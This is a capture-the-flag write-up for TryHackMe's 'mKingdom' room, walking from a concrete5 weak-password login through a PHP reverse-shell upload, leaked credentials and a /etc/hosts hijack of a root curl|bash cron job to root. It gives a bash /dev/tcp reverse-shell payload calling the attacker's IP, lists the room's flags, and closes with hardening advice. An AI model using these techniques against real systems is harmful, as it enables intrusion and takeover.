# TryHackMe – mKingdom Writeup

**Platform:** TryHackMe
**Room:** mKingdom
**Difficulty:** Medium
**Target:** `10.112.160.31`
**Flags:** `user.txt`, `root.txt`
**Key vectors:** Open administrator panel with default/weak credentials → allowed-file-type bypass → PHP web shell → credential leak in `database.php` → credential leak in environment variables → writable `/etc/hosts` + insecure root cronjob (`curl | bash`) → remote code execution as root

---

## 1. Reconnaissance

### 1.1 Port scanning

A full TCP port scan was run first to find every open port:

```bash
nmap -p- -v 10.112.160.31
```

Result: only one open port was found.

```
PORT   STATE SERVICE
85/tcp open  mit-ml-dev
```

A follow-up service/version scan was run against that port:

```bash
nmap -p 85 -A 10.112.160.31
```

```
PORT   STATE SERVICE VERSION
85/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
|_http-title: 0H N0! PWN3D 4G4IN
```

### 1.2 Initial web inspection

Browsing to `http://10.112.160.31:85` showed what looked like a defacement page: black background, a Bowser logo, and the text *"Bwa, ha, ha, pathetic, you'll never learn!"*

![Defacement home page](images/01_defacement_home.png)

### 1.3 Directory / content enumeration

`feroxbuster` was used to enumerate hidden paths:

```bash
feroxbuster -u http://10.112.160.31:85/
```

Notable findings:

- `/app/` → redirects to `/app/
` application
- `/app/castle/` → redirects to a second application
- Directory structure under `/app/castle/` (`concrete/`, `application/`, `packages/`, `updates/`, `concrete/dispatcher.php`, `concrete/composer.json`) strongly indicated a **Concrete5 CMS** install
- Directory listing was enabled on several paths, including `/app/castle/concrete/`, `/app/castle/packages/` and `/app/castle/updates/`

Navigating to `/app/castle/` revealed **"Toad's Website"**, with Blog and Contact tabs and a search bar:

![Toad's Website](images/02_toad_website.png)

The page footer confirmed the CMS and also exposed a discreet **Log in** link:

![Footer – concrete5 CMS](images/04_footer_concrete5.png)

### 1.4 Blog dead end

The blog page at `/app/castle/index.php/blog/hello-world` exposed an "Add Message" form (name, email, website, captcha, message, image upload):

![Add Message form](images/03_add_message_form.png)

This form was tested as a possible injection/upload vector, but it turned out to be a **dead end** — no useful vulnerability was found here.

---

## 2. Initial Access

### 2.1 Admin panel login

The hidden **Log in** link found in the footer led to the concrete5 admin login page. Default/weak credentials were tried:

```
Username: admin
Password: password
```

This worked, granting access to the dashboard at `/app/castle/index.php/dashboard/welcome` as the `admin` user:

![Admin dashboard](images/05_admin_dashboard.png)

### 2.2 Bypassing the file-upload extension filter

Inside the dashboard, the **Files** section offered a file-upload feature. An attempt to upload a PHP reverse shell was blocked because `.php` was not an allowed file extension.

The **System & Settings → Allowed File Types** page was found to be editable, so `.php` was added to the allow-list, removing the server-side restriction.

### 2.3 Uploading and triggering the web shell

With `.php` now allowed, a PHP reverse shell (`rev-shell.php`) was uploaded through the Files manager. Its file properties page exposed the direct URL to the uploaded file.

A listener was started locally:

```bash
nc -nvlp 4444
```

Browsing to the uploaded shell's URL triggered it, returning a reverse shell as `www-data`:

![www-data reverse shell](images/06_www_data_shell.png)

```
uid=33(www-data) gid=33(www-data) groups=33(www-data),1003(web)
Linux mkingdom.thm 4.4.0-148-generic — Ubuntu 14.04.1
```

---

## 3. Lateral Movement: `www-data` → `toad`

### 3.1 Credential leak in `database.php`

Enumerating `/var/www/html`, the Concrete5 database configuration file was found:

```
/var/www/html/app/castle/application/config/database.php
```

```php
<?php
return [
  'default-connection' => 'concrete',
  'connections' => [
    'concrete' => [
      'driver' => 'c5_pdo_mysql',
      'server' => 'localhost',
      'database' => 'mKingdom',
      'username' => 'toad',
      'password' => 'toadisthebest',
      ...
    ],
  ],
];
```

This leaked a password (`toadisthebest`) associated with the `toad` account.

### 3.2 Shell upgrade and switching user

The initial shell could not run `su` directly:

```
su: must be run from a terminal
```

A PTY upgrade fixed this:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

After the upgrade, switching to `toad` succeeded using the leaked password:

![su toad](images/07_su_toad.png)

```bash
su toad
# Password: toadisthebest
```

### 3.3 Hint toward the next user

Inside `toad`'s home directory, no flag was present — only an ASCII-art file:

![toad home directory – smb.txt](images/08_toad_home_smb_ascii.png)

```
toad@mkingdom:~$ cat smb.txt
Save them all Mario!
```

This hinted at another user account, `mario`.

---

## 4. Lateral Movement: `toad` → `mario` & User Flag

### 4.1 Credential leak in environment variables

Checking the environment as `toad` revealed a suspicious variable:

```bash
env
```

```
PWD_token=aWthVGVOVEFOdEVTCg==
```

Decoding the Base64 value gave a plaintext password:

```
ikaTeNTANtES
```

### 4.2 Switching to `mario`

```bash
su mario
# Password: ikaTeNTANtES
```

This succeeded, granting a shell as `mario`.

### 4.3 Retrieving the user flag

```bash
mario@mkingdom:~$ ls -la
...
-rw-r--r-- 1 root root 38 Nov 27 2023 user.txt
```

`user.txt` was owned by `root` and standard permission bits blocked a normal read:

```bash
mario@mkingdom:~$ cat user.txt
cat: user.txt: Permission denied

mario@mkingdom:~$ chmod 777 user.txt
chmod: changing permissions of 'user.txt': Operation not permitted
```

The flag was still readable as printable text using `strings`:

```bash
mario@mkingdom:~$ strings user.txt
thm{030a769febb1b3291da1375234b84283}
```

**User flag:** `thm{030a769febb1b3291da1375234b84283}`

---

## 5. Privilege Escalation Enumeration

Manual enumeration and a MySQL database review did not turn up anything useful. `linpeas.sh` and the process-monitoring tool `pspy64` were then run.

Two key weaknesses were identified:

1. **`/etc/hosts` was writable** by the current (non-root) user.
2. **A root cronjob** repeatedly executed a remote script over HTTP and piped it into `bash`:

```
2026/12/04 02:47:01 CMD: UID=0 PID=13732 | /bin/sh -c curl mkingdom.thm:85/app/castle/application/counter.sh | bash >> /var/log/up.log
2026/12/04 02:47:01 CMD: UID=0 PID=13731 | CRON
```

This is a classic **DNS/host hijack → `curl | bash` RCE** pattern: since `mkingdom.thm` resolves via `/etc/hosts`, and that file is writable, the hostname can be redirected to an attacker-controlled web server that serves a malicious `counter.sh`.

---

## 6. Privilege Escalation to Root

### 6.1 Spoofing the hostname resolution

The entry in `/etc/hosts` pointing `mkingdom.thm` to its local address was replaced with the attacker's IP (`192.168.157.141`):

```bash
sed 's/^127\.0\.1\.1.*mkingdom\.thm.*/192.168.157.141 mkingdom.thm/' /etc/hosts > /tmp/hosts.new
cat /tmp/hosts.new > /etc/hosts
```

### 6.2 Recreating the expected path and payload

On the attacking machine, the exact directory path requested by the cronjob's `curl` call was recreated so the HTTP server would serve the right file at the right path:

```bash
mkdir -p ~/TryHackMe/Mkingdom/app/castle/application
cd ~/TryHackMe/Mkingdom/app/castle/application
```

A `counter.sh` file was placed there containing a reverse-shell one-liner:

```bash
#!/bin/bash
bash -i >& /dev/tcp/192.168.157.141/4445 0>&1
```

### 6.3 Serving the payload and catching the shell

An HTTP server was started from the root of the recreated path structure, and a listener opened on the reverse-shell port:

![Starting the local HTTP server on port 85](images/09_python_http_server.png)

```bash
sudo python3 -m http.server 85
```

```bash
nc -nlvp 4445
```

When the root cronjob next fired, it resolved `mkingdom.thm` to the attacker's machine (via the poisoned `/etc/hosts`), downloaded the malicious `counter.sh`, and executed it as root — returning a shell with `uid=0`:

![Root shell and root flag](images/10_root_shell_flag.png)

```
root@mkingdom:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### 6.4 Retrieving the root flag

As with the user flag, a direct `cat` was blocked:

```bash
root@mkingdom:~# cat root.txt
cat: root.txt: Permission denied
```

`strings` again retrieved the flag content:

```bash
root@mkingdom:~# strings root.txt
thm{e8b2f52d88b9930503cc16ef48775df0}
```

**Root flag:** `thm{e8b2f52d88b9930503cc16ef48775df0}`

---

## 7. Summary of the Attack Chain

| Step | Vector |
|---|---|
| Recon | Single open port (85/tcp), Apache + concrete5 CMS identified via directory enumeration |
| Initial access | Weak admin credentials (`admin`/`password`) on the concrete5 dashboard |
| Privilege gain (web) | Edited "Allowed File Types" setting to permit `.php`, uploaded a PHP reverse shell → shell as `www-data` |
| Lateral movement 1 | Plaintext DB credentials in `database.php` → password reused for `toad` |
| Lateral movement 2 | Base64-encoded credential in a `PWD_token` environment variable → password for `mario` |
| Privilege escalation | Writable `/etc/hosts` + root cronjob doing `curl mkingdom.thm/.../counter.sh | bash` → DNS hijack to attacker-controlled server → RCE as root |

---

## 8. Remediation / Hardening Notes

- **Admin credentials:** Never leave default or weak credentials (`admin`/`password`) on an exposed CMS admin panel; enforce strong, unique passwords and consider MFA.
- **Upload restrictions:** "Allowed file types" should not be editable by any role that can also upload files without additional review; validate file content/type server-side, not just by extension, and store uploads outside the web root or disable execution in the upload directory.
- **Credential hygiene:** Do not store plaintext database credentials in web-readable config files without additional filesystem protections, and never store secrets in environment variables accessible to other local users/processes.
- **Filesystem permissions:** `/etc/hosts` should never be writable by non-root users — restrict it to `root:root`, mode `644`.
- **Cron job safety:** Never pipe the output of a network fetch directly into an interpreter (`curl ... | bash`). Use local, version-controlled scripts, verify integrity with checksums/signatures, and avoid resolving hostnames that could be hijacked via local DNS/hosts manipulation.

---

*Writeup compiled from a completed TryHackMe room (`mKingdom`); all target IPs, credentials and flags are specific to that isolated lab instance.*
